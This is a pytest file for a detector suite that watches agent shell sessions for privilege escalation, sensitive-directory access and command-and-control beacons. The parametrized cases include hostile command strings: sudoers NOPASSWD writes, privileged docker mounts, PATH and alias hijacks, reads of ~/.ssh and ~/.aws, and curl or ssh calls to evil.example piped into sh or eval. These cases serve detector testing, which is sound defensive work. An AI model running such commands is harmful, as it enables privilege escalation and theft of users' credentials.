"""Three false alarms measured on real ordinary sessions (verdict of 2061eab):
a `sudo -n true` probe, a listing of an app folder under ~/.config, and a
local poll whose curl label names a program. Each is let go only on proof;
the attack shapes beside it keep develop's finding."""

from __future__ import annotations

import random
import time
from datetime import datetime, timedelta

import pytest

from agentwatch import suppress
from agentwatch.detectors.registry import create_registry
from agentwatch.detectors.security.network import C2CommunicationDetector
from agentwatch.detectors.security.privilege import (
    PrivilegeEscalationDetector,
    SensitiveDirectoryAccessDetector,
)
from agentwatch.parser.models import Action, ActionBuffer, ToolType


def _buf(*commands: str) -> ActionBuffer:
    buf = ActionBuffer()
    for i, command in enumerate(commands):
        buf.add(Action(timestamp=datetime(2026, 12, 24, 12, 0) + timedelta(seconds=i),
                       tool_name="Bash", tool_type=ToolType.BASH, success=True,
                       command=command))
    return buf


def _fast_and_safe(detector, unit: str) -> None:
    """Linear, no crash: just under the readers' limits, and at 1 MB."""
    for size in (19_000, 60_000, 1_000_000):
        text = unit * (size // len(unit))
        start = time.perf_counter()
        detector.check(_buf(text))
        assert time.perf_counter() - start < 1.0, (unit, size)


_FUZZ = ["sudo", "-n", "true", ":", "-v", " ", "\n", ";", "&&", "|", "(", ")", "{", "}", "'",
         '"', "$(", "`", "<<EOF", "EOF", ">", "<", "\\", "#", "if", "then", "fi", "echo", "ls",
         "~/.config/app", "mkdir",
         "curl", "-w", "http", "localhost", "sleep 1;", "/dev/null", "2>&1", "head", "\x00", "é"]


def _fuzz(detector) -> None:
    rnd = random.Random(7)
    for _ in range(1500):
        detector.check(_buf("".join(
            rnd.choice(_FUZZ) + rnd.choice(["", " "]) for _ in range(rnd.randint(1, 25)))))


class TestSudoProbe:
    @pytest.mark.parametrize("cmd", [
        "sudo -n true", "sudo true", "sudo -n :", "sudo -v", "sudo -n -v", "sudo -k", "sudo -K",
        "sudo -n true 2>/dev/null && echo yes || echo no",
        "if sudo -n true 2>/dev/null; then echo ok; else echo no; fi",
        "command -v sudo >/dev/null && sudo -n true; echo $?", "id; whoami; sudo -k; exit 0",
        '# can we use sudo?\nsudo -n true && echo "sudo: no password" || echo "sudo asks"',
    ])
    def test_a_probe_is_no_finding(self, cmd):
        assert PrivilegeEscalationDetector().check(_buf(cmd)) is None

    @pytest.mark.parametrize("cmd", [
        "sudo -n true && sudo rm -rf /opt/x", "sudo -n true; pkexec apt install x",
        "sudo -n true; doas id", "sudo -n true | sudo sh", "sudo ./true", "sudo /tmp/true",
        "sudo -n sh -c true", "sudo -u root true", "sudo -n true x", "sudo -k rm x",
        "sudo -S true", "sudo true \\\n; sudo id", "sudo -n 'true' && su - x",
        "true(){ id; }; sudo true", "true\\\n () { id; }; sudo true",
        "function true { id; }; sudo true",
        "PATH=/tmp:$PATH sudo true", "export PATH=/tmp:$PATH; sudo true",
        "alias sudo='sudo rm'; sudo true", "alias true=x; sudo true",
        "echo 'sudo id' | sh; sudo -n true", "sudo -n true; echo 'sudo id' | sh",
        "{ sudo -n true; echo 'sudo id'; } | sh", "f(){ echo 'sudo id'; }; sudo -n true; f | sh",
        "sudo -n true; echo 'sudo id' > x.sh; sh x.sh", "sudo -n true; > x.sh echo 'sudo id'",
        "exec > x.sh; sudo -n true; echo sudo id", 'sudo -n true; echo "$(sudo id)"',
        "sudo -n true; echo <(sudo id)", "sudo -n true $(sudo id)", "sudo 2>$(sudo id) -n true",
        "bash <<EOF\nsudo -n true\nEOF", "sudo sh <<EOF\nsudo -n true\nEOF",
        "bash -c 'sudo -n true'", "xargs sudo -n true", "while sudo -n true; do sudo id; done",
        "sudo -n true; echo 'sudo id'; $_", "sudo -n true; echo 'sudo id'; ${_}",
        "sudo -n true; echo 'sudo id'; $\\\n_", "sudo -n true; x=_; echo 'sudo id'; ${!x}",
        "sudo -n true; trap 'bash -c \"$BASH_COMMAND\"' DEBUG; echo sudo id",
        "coproc { sudo -n true; echo 'sudo id'; }; sh <&${COPROC[0]}",
        "a[$i #x]=1; sudo -n true; sudo id", "sudo -n true; echo 'x", "sudo -n true\x0bid",
        "cd /etc; sudo -n true; chmod 600 shadow", "sudo -n true; source x.sh",
        # QA #330: a program outside the closed set may do anything
        "sudo -n true; echo 'x ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/x",
        "sudo -n true; echo x | tee /etc/sudoers.d/x", "sudo -n true; ${HOME}id",
        "sudo -n true; $?echo x", "sudo -n true; cp x /etc/sudoers.d/x",
        "sudo -n true; su root", "sudo -n true; su", "sudo -n true; run0 id",
        "sudo -n true; docker run -v /:/m --privileged x", "sudo -n true; nsenter -t 1 -m sh",
        "sudo -n true; crontab x", "sudo -n true; ./install.sh", "sudo -n true; visudo",
        "sudo -n true; usermod -aG sudo x", "sudo -n true; ls", "sudo -n true; command su",
        "X=1 sudo -n true", "sudo -n true; printf -v PATH /tmp", "sudo -n true <<< x",
        "sudo -n true; chmod 600 key.txt", "(sudo -n true)", "echo pw | sudo -S true",
        "sudo -n true; chmod u+s f", "sudo -n true; " + "x " * 40_000,
    ])
    def test_anything_else_keeps_the_finding(self, cmd):
        w = PrivilegeEscalationDetector().check(_buf(cmd))
        assert w is not None and w.severity.value == "critical"

    @pytest.mark.parametrize("cmd", [
        "sudo -n true && echo ok; pkexec apt-get install x", "sudo -n true; chmod u+s f",
        "sudo -n true && sudo systemctl restart nginx", "cd /x; sudo id",
    ])
    def test_the_evidence_is_the_whole_command(self, cmd):
        assert PrivilegeEscalationDetector().check(_buf(cmd)).details["command"] == cmd

    def test_a_probe_never_stands_for_a_later_command(self):
        w = PrivilegeEscalationDetector().check(_buf("sudo -n true", "ls", "pkexec apt install x"))
        assert w.details["command"] == "pkexec apt install x"

    @pytest.mark.parametrize("cmd", [
        "sudo -n true && sudo systemctl restart nginx", "sudo systemctl restart nginx"])
    def test_suppressing_one_command_never_hides_a_later_one(self, cmd):
        def scan(actions):
            return create_registry(mode="security").scan(actions, ActionBuffer())

        def sudo(warnings):
            return [w for w in warnings if w.signal == "privilege_escalation"]

        entry = suppress.Entry("user", "reviewed", id=suppress.finding_id(
            sudo(scan(_buf(cmd).actions))[0]))
        for later in ("sudo bash /tmp/x.sh", "sudo -n true && sudo bash /tmp/x.sh"):
            actions = _buf(cmd, later).actions
            kept = suppress.resolve(
                suppress.Suppressions(entries=[entry]), scan(actions), actions, scan).kept
            assert later in [w.details["command"] for w in sudo(kept)]

    @pytest.mark.parametrize("unit", [
        "sudo -n true;", "sudo -n true;echo sudo;", "sudo -n true|head\n", "true ", "sudo(",
        "sudo -n true;#x\n", "#sudo\n", "sudo -n true;>x\n", "\\\nsudo "])
    def test_linear(self, unit):
        _fast_and_safe(PrivilegeEscalationDetector(), unit)

    def test_fuzz(self):
        _fuzz(PrivilegeEscalationDetector())


class TestConfigListing:
    @pytest.mark.parametrize("cmd", [
        "ls ~/.config/app", "ls -la ~/.config/app/ 2>/dev/null", "ls $HOME/.config/app",
        'ls "${HOME}/.config/My App/x"', "ls -R /home/dev/.config/app", "ls ~/.config/ghostty",
        "ls -d ~/.config/app* 2>/dev/null", "ls -la ~/.config/app* | sort -r | head -20",
        "cd /home/dev/src/app && ls ~/.config/app*; pwd", "ls ~/.config/app || echo none",
        "# look\nls ~/.config/app ~/.local/share/app 2>/dev/null | head -20",
        "[ -d ~/.config/app ] && echo yes || echo no", "test -e ~/.config/app; stat ~/.config/app",
        'echo "== ~/.config/app =="; ls -1 ~/.config/app | grep -i theme | wc -l; echo "rc $?"',
    ])
    def test_listing_an_app_folder_is_no_finding(self, cmd):
        assert SensitiveDirectoryAccessDetector().check(_buf(cmd)) is None

    @pytest.mark.parametrize("cmd", [
        # reads, copies, archives, searches, writes
        "cat ~/.config/app/x", "cp -r ~/.config/app /tmp", "tar cf x.tar ~/.config/app",
        "grep -r key ~/.config/app", "find ~/.config/app -type f", "echo x > ~/.config/app/f",
        "ls ~/.config/app; cat ~/.config/app/x", "ls ~/.config/app/ && cd ~/.config && cat app/x",
        "cd ~/.config/app/ && ls", "cat > ~/.config/app/f <<EOF\nx\nEOF",
        "mkdir -p ~/.config/app && cat > ~/.config/app/f <<EOF\nx\nEOF",
        "ls ~/.config/app >> ~/.config/app/f", "ls < ~/.config/app/f",
        # names passed on
        "ls ~/.config/app | xargs cat", "ls ~/.config/app | head | xargs cat",
        "ls ~/.config/app | wc --files0-from=-", "ls ~/.config/app | grep -f - x",
        "ls ~/.config/app > /tmp/n; cat /tmp/n", "ls ~/.config/app | while read f; do cat $f; done",
        "{ ls ~/.config/app; } | xargs cat", "f(){ ls ~/.config/app; }; f | xargs cat",
        "cat $(ls ~/.config/app/x)", "for f in $(ls ~/.config/app/); do cat $f; done",
        "ls ~/.config/app/x; cat $_", "mkdir ~/.config/app/x; cp k ${_}",
        "mkdir -pv ~/.config/app/x | while read a b; do cat $b; done",
        "exec > n; ls ~/.config/app/", "ls ~/.config/app/ `cat x`",
        # substitutions, aliases, wrappers, evasions
        "ls $(cat ~/.config/app/y)", "ls ~/.config/app/ <(cat ~/.config/app/y)",
        "alias ls=cat; ls ~/.config/app/x", "ls(){ cat x; }; ls ~/.config/app/x",
        "PATH=/tmp:$PATH ls ~/.config/app", "export PATH=/tmp; ls ~/.config/app",
        "sudo ls ~/.config/app", "xargs ls ~/.config/app/", "./ls ~/.config/app/",
        "D=~/.config/app/x; ls $D; cat $D", 'ls ~/.config/app; cat ~/.con"fi"g/app/x',
        "ls ~/.config/app; cat ~/.c*/app/x", "ls ~/.config/app; bash -c 'cat x'",
        "bash -c 'ls ~/.config/app'", "ls ~/.config/app \\\n; cat ~/.config/app/x",
        "ls ~/.config/app; echo 'x", "ls ~/.config/app; cat $XDG_CONFIG_HOME/app/x",
        # credentials and other sensitive directories
        "ls ~/.config/gh", "ls ~/.config/gcloud/", "ls ~/.config/GH/", "ls ~/.config/app/../gh",
        "ls ~/.config/./gh", "ls ~/.config//gh", "ls ~/.config/*/", "ls ~/.config/{gh,x}",
        "ls ~/.config/g\\h", "ls ~/.config/", "ls ~/.config/app/credentials.json",
        "ls ~/.config/app/ ~/.ssh", "ls ~/.config/app/ ~/.aws/credentials",
        "ls ~/.config/app ~/.aws", "ls ~/.config/app ~/.kube/", "ls ~/.config/app ~/.AWS",
        "ls ~/.config/app; tar cf x.tar ~/.aws", "ls ~/.config/app $HOME/.docker",
        "ls ~/.config/app /etc/ssl", "ls ~/.ssh/", "ls ~/.gnupg/", "mkdir ~/.ssh/x",
        "ls ~root/.config/app", "ls /root/.config/app", "ls /srv/x/.config/app",
        "ls ~/.config/app/; ls ~/.config/gh/",
        # QA #330: every program must be known, no home folder may be named
        "mkdir -p ~/.config/app", "mkdir -p ~/.config/autostart && cp -r payload/. ~",
        "mkdir -p ~/.config/autostart && ./install.sh", "ls ~/.config/app; grep -r token ~",
        "ls ~/.config/app; tar cz ~ > x.tgz", "ls ~/.config/app; cp -a /home/u /tmp/x",
        "ls ~/.config/app; du -sh ~", "ls ~/.config/app; git status",
        "ls ~/.config/app; cat README.md", "ls ~/.config/app; head notes.txt",
        "ls ~/.config/app | sort notes.txt", "ls ~/.config/app | sort -o x",
        "ls ~/.config/app | grep -ex notes.txt", "ls ~/.config/app; grep x notes.txt",
        *(f"ls ~/.config/app {home}" for home in (
            "~", "~/", "~dev", "$HOME", "/", "/home", "/home/u/", "//home//u", "/Users/u",
            "/root", "/home/*/x", "{~,x}", "$HOMEX", "$X", "../..")),
        "cd && ls ~/.config/app", "cd ~ && ls ~/.config/app/", "cd - && ls ~/.config/app",
        "ls ~/.config/app; ${HOME}pwd",
        # globs
        "ls ~/.config/app/*", "ls ~/.config/a*p", "ls ~/.config/app?", "ls ~/.config/[a]pp",
        "ls ~/.config/*", "ls ~/.config/g*", "ls ~/.config/SL*", "ls ~/.config/auto*",
        "ls ~/.config/sys*", "echo ~/.config/gh/*", 'echo "at ~/.config/gh/"',
        "ls ~/.config/app; " + "x " * 40_000,
    ])
    def test_anything_else_keeps_the_finding(self, cmd):
        assert SensitiveDirectoryAccessDetector().check(_buf(cmd)) is not None

    @pytest.mark.parametrize("app", [
        "solana", "stripe", "argocd", "helm", "composer", "pypoetry", "hcloud", "scw", "linode-cli",
        "netlify", ".wrangler", "supabase", "ngrok", "tea", "doppler", "infisical",
        "BraveSoftware", "microsoft-edge", "vivaldi", "opera", "google-chrome-beta", "Bitwarden",
        "keepassxc", "gopass", "rbw", "filezilla", "remmina", "msmtp", "Slack", "discord",
        "Signal", "autostart", "systemd", "azure", "kube", "Exodus", "com.vercel.cli", "1Password",
    ])
    def test_a_credential_or_startup_folder_keeps_the_finding(self, app):
        for cmd in (f"ls ~/.config/{app}/", f"ls ~/.config/{app}*", f"ls ~/.config/{app[:3]}*"):
            assert SensitiveDirectoryAccessDetector().check(_buf(cmd)) is not None, cmd

    def test_a_listing_never_stands_for_a_later_read(self):
        w = SensitiveDirectoryAccessDetector().check(
            _buf("ls ~/.config/app", "cat ~/.config/app/x"))
        assert w.details["path"] == "cat ~/.config/app/x"

    def test_a_file_tool_keeps_the_finding(self):
        buf = _buf("x")
        buf.actions[0].command, buf.actions[0].file_path = None, "/home/dev/.config/app/x"
        assert SensitiveDirectoryAccessDetector().check(buf) is not None

    @pytest.mark.parametrize("unit", [
        "ls ~/.config/a;", "ls ~/.config/a|head\n", "ls ~/.config/a ", "~/.config/a ",
        "echo ~/.config/a;", "[ ~/.config/a/token ];"])
    def test_linear(self, unit):
        _fast_and_safe(SensitiveDirectoryAccessDetector(), unit)

    def test_fuzz(self):
        _fuzz(SensitiveDirectoryAccessDetector())


class TestBeaconLabels:
    @pytest.mark.parametrize("cmd", [
        "npm test; (npm run dev > /tmp/d.log 2>&1 &); sleep 8;"
        " curl -s -o /dev/null -w \"http %{http_code}\\n\" http://localhost:5173/",
        "sleep 2; curl -s -w 'http=%{http_code} curl ok' localhost:3000 | tail -1",
        "sleep 2; curl -s -w'http %{http_code}' localhost:3000 || true",
        "sleep 2; curl -s --write-out='http %{http_code}' localhost:3000",
        "sleep 2; curl -s -H 'X-Client: curl http' -A 'http ping' -o http localhost:3000",
        "sleep 2; wget -q -O http localhost:3000", "sleep 1; echo 'http status:'; curl localhost",
        "sleep 1; echo curl says; curl -s localhost:3000",
        "for i in 1 2 3; do sleep 1; curl -s -w 'http %{http_code}' localhost:3000; done",
    ])
    def test_a_word_in_a_label_is_not_a_program(self, cmd):
        assert C2CommunicationDetector().check(_buf(cmd)) is None

    @pytest.mark.parametrize("cmd", [
        # a second client that leaves the machine
        "sleep 2; curl -w 'http %{http_code}' localhost:3000; curl https://evil.example/c",
        "sleep 2; curl -w 'http' localhost:3000; curl evil.example",
        "sleep 2; curl -w 'http' localhost:3000 evil.example",
        "sleep 2; curl -w 'http' localhost:3000; http evil.example",
        "sleep 2; curl -w 'http' localhost:3000; nohup npx http evil.example",
        "sleep 2; curl -w 'http' localhost:3000; gh api /x", "sleep 2; curl -w http evil.example",
        "sleep 2; curl -w 'http' localhost:3000; docker exec c curl evil.example",
        "sleep 2; curl -w 'curl' localhost:3000; docker exec c sh -c 'curl evil.example'",
        "sleep 2; curl -w 'ssh' localhost:3000; s\"s\"h u@evil.example",
        # the label itself runs, or holds something that does
        "sleep 2; curl -w 'ssh evil.example' localhost:3000 | sh",
        "sleep 2; curl -w 'curl evil.example' localhost:3000 | head -1 | bash",
        "sleep 2; curl -w 'ssh evil.example' localhost:3000 > x.sh; sh x.sh",
        "sleep 2; { true; curl -w 'ssh evil.example' localhost:3000; } | sh",
        "f(){ curl -w 'ssh evil.example' localhost:3000; }; sleep 2; f | sh; curl localhost",
        "sleep 2; X=$(curl -w 'ssh evil.example' localhost:3000); eval $X",
        "sleep 2; curl -w 'ssh evil.example' localhost:3000 | tee x.sh; sh x.sh",
        "exec > x.sh; sleep 2; curl -w 'ssh evil.example' localhost:3000; sh x.sh",
        'sleep 2; curl -w "$(ssh evil.example)" localhost:3000',
        "sleep 2; curl -H \"X: `ssh evil.example`\" localhost:3000",
        "sleep 2; curl -o >(ssh evil.example) localhost:3000",
        "sleep 2; curl localhost/$(ssh evil.example)",
        "sleep 2; echo $(ssh evil.example); curl localhost",
        "sleep 2; echo 'ssh evil.example' | sh; curl localhost",
        "sleep 2; echo 'ssh evil.example' > x.sh; curl localhost",
        "f(){ curl -w 'ssh evil.example' localhost:3000; }; sleep 2; curl localhost;"
        " bash -c \"$(f)\"",
        "sleep 2; curl -w '%output{x.sh}ssh evil.example' localhost:3000; sh x.sh",
        "sleep 2; curl -w $'%out\\x70ut{x.sh}ssh evil.example' localhost:3000; sh x.sh",
        "sleep 2; curl -w \"%out${E}put{x.sh}ssh evil.example\" localhost:3000; sh x.sh",
        "sleep 2; curl localhost; echo 'ssh evil.example'; trap \"$_\" EXIT",
        "alias head=sh\nsleep 2; curl -w 'ssh evil.example' localhost:3000 | head",
        "alias echo=eval\nsleep 2; echo ssh evil.example; curl localhost",
        "a=(echo ssh evil.example); sleep 2; curl localhost; \"${a[@]:1}\"",
        "sleep 2; curl localhost; bash <<EOF\ncurl -w 'http' evil.example\nEOF",
        # options that change where it goes
        "sleep 2; curl -w 'http' -x evil.example:80 localhost:3000",
        "sleep 2; curl -w 'http' -K cfg localhost:3000",
        "sleep 2; curl -w 'http' localhost:3000 -d @f",
        "sleep 2; curl -w \\\n http evil.example; curl localhost",
        "sleep 2; curl -w 'http' localhost:3000; " + "x " * 11_000,
    ])
    def test_anything_else_keeps_the_critical(self, cmd):
        w = C2CommunicationDetector().check(_buf(cmd))
        assert w is not None and w.signal == "c2_beacon" and w.severity.value == "critical"

    @pytest.mark.parametrize("unit", [
        "sleep 1; curl -w http localhost;", "sleep 1; curl -w http localhost|head\n",
        "sleep 1; curl " + "-w http " * 40, "sleep 1;curl;echo http;", "sleep 1; curl -w "])
    def test_linear(self, unit):
        _fast_and_safe(C2CommunicationDetector(), unit)

    def test_fuzz(self):
        _fuzz(C2CommunicationDetector())
